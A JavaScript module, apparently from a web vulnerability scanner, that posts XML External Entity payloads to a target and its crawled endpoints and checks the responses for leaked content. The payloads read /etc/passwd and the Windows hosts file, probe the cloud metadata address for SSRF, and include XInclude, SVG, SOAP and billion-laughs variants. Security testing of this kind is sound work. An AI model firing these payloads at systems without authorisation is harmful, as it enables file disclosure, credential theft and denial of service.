const { fetchPage, makeResult, logRequest } = require('./utils');

async function scanXXE(targetUrl, crawlData) {
    const results = [];
    results._requestLog = [];

    // XXE payloads for XML-accepting endpoints
    const marker = 'bughunterxxeprobe';
    const xxePayloads = [
        {
            n: 'Basic XXE /etc/passwd',
            body: `<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>`,
            sig: ['root:', 'bin:', 'nobody:']
        },
        {
            n: 'XXE Win hosts',
            body: `<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///C:/Windows/System32/drivers/etc/hosts">]><root>&xxe;</root>`,
            sig: ['localhost', '127.0.0.1']
        },
        {
            n: 'XXE /etc/hostname',
            body: `<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]><root>&xxe;</root>`,
            sig: []
        },
        {
            n: 'Parameter Entity XXE',
            body: `<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd">%xxe;]><root>test</root>`,
            sig: ['root:']
        },
        {
            n: 'XXE SSRF Internal',
            body: `<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><root>&xxe;</root>`,
            sig: ['ami-', 'instance', 'meta-data']
        },
        {
            n: 'XXE via XInclude',
            body: `<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>`,
            sig: ['root:']
        },
        {
            n: 'XXE Billion Laughs (DoS probe)',
            body: `<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">]><root>&lol2;</root>`,
            sig: [],
            checkError: true
        },
        {
            n: 'SVG XXE',
            body: `<?xml version="1.0" standalone="yes"?><!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>`,
            sig: ['root:'],
            contentType: 'image/svg+xml'
        },
        {
            n: 'SOAP XXE',
            body: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><test>&xxe;</test></soap:Body></soap:Envelope>`,
            sig: ['root:'],
            contentType: 'text/xml'
        }
    ];

    const xmlErrorSigs = [
        /XML.*pars(e|ing).*error/i, /SAXParseException/i, /XMLSyntaxError/i,
        /simplexml_load/i, /DOMDocument/i, /lxml\.etree/i,
        /org\.xml\.sax/i, /javax\.xml/i, /System\.Xml/i,
        /ENTITY.*not.*allowed/i, /DOCTYPE.*not.*allowed/i,
        /external.*entity/i, /entity.*reference/i
    ];

    const contentTypes = [
        'application/xml', 'text/xml', 'application/soap+xml',
        'application/xhtml+xml', 'image/svg+xml'
    ];

    // Test the main URL and API endpoints with XML content types
    const endpoints = [targetUrl];
    if (crawlData && crawlData.endpoints) {
        crawlData.endpoints.slice(0, 10).forEach(e => endpoints.push(e.url));
    }
    if (crawlData && crawlData.forms) {
        crawlData.forms.filter(f => f.method === 'POST').slice(0, 5).forEach(f => endpoints.push(f.action));
    }

    const testedEndpoints = new Set();
    for (const endpoint of endpoints) {
        if (testedEndpoints.has(endpoint)) continue;
        testedEndpoints.add(endpoint);

        for (const payload of xxePayloads) {
            const ct = payload.contentType || 'application/xml';
            try {
                const res = await fetchPage(endpoint, {
                    method: 'POST',
                    data: payload.body,
                    headers: { 'Content-Type': ct },
                    timeout: 8000
                });
                results._requestLog.push(logRequest('POST', endpoint, res.status, res._elapsed, `xxe:${payload.n}`));
                const body = typeof res.data === 'string' ? res.data : '';

                // Check for file content signatures
                for (const sig of payload.sig) {
                    if (body.includes(sig)) {
                        results.push(makeResult('xxe', `XXE: ${payload.n}`, 'critical',
                            `XML External Entity injection confirmed! Found "${sig}" in response at ${endpoint}.`,
                            { endpoint, payload: payload.n, signature: sig }));
                        break;
                    }
                }

                // Check for XML parsing errors (indicates XML is being processed)
                for (const errSig of xmlErrorSigs) {
                    if (errSig.test(body)) {
                        results.push(makeResult('xxe', `XML Parser: ${endpoint}`, 'medium',
                            `XML parser error triggered: ${errSig.source}. Endpoint processes XML — further XXE testing recommended.`,
                            { endpoint, error: errSig.source }));
                        break;
                    }
                }

                // Check if XML was processed (non-error 200 response to XML)
                if (res.status === 200 && body.length > 0 && !payload.checkError) {
                    // Check if our entity was consumed somehow
                    if (body !== payload.body && body.length > 20) {
                        // Response is different from input — parser processed it
                    }
                }
            } catch { }
        }

        // Test if endpoint accepts XML by sending XML with different content types
        for (const ct of contentTypes) {
            try {
                const testXml = `<?xml version="1.0"?><root><test>${marker}</test></root>`;
                const res = await fetchPage(endpoint, {
                    method: 'POST',
                    data: testXml,
                    headers: { 'Content-Type': ct },
                    timeout: 5000
                });
                results._requestLog.push(logRequest('POST', endpoint, res.status, res._elapsed, `xxe-probe:${ct}`));
                const body = typeof res.data === 'string' ? res.data : '';

                if (res.status < 400 && body.includes(marker)) {
                    results.push(makeResult('xxe', `XML Reflected: ${ct}`, 'medium',
                        `Endpoint ${endpoint} accepts and reflects XML with ${ct}. XXE may be possible.`,
                        { endpoint, contentType: ct }));
                }
            } catch { }
        }
    }

    // Check for XML upload endpoints
    if (crawlData && crawlData.forms) {
        const fileUploadForms = crawlData.forms.filter(f =>
            f.inputs.some(i => i.type === 'file')
        );
        if (fileUploadForms.length > 0) {
            results.push(makeResult('xxe', `${fileUploadForms.length} file upload form(s)`, 'low',
                'File upload forms detected — test with malicious XML/SVG/DOCX files for XXE.',
                { forms: fileUploadForms.map(f => f.action) }));
        }
    }

    if (results.filter(r => r.severity !== 'info').length === 0) {
        results.push(makeResult('xxe', 'No XXE vulnerabilities found', 'info', `Tested ${xxePayloads.length} payloads on ${testedEndpoints.size} endpoint(s).`));
    }
    return results;
}

module.exports = { scanXXE };
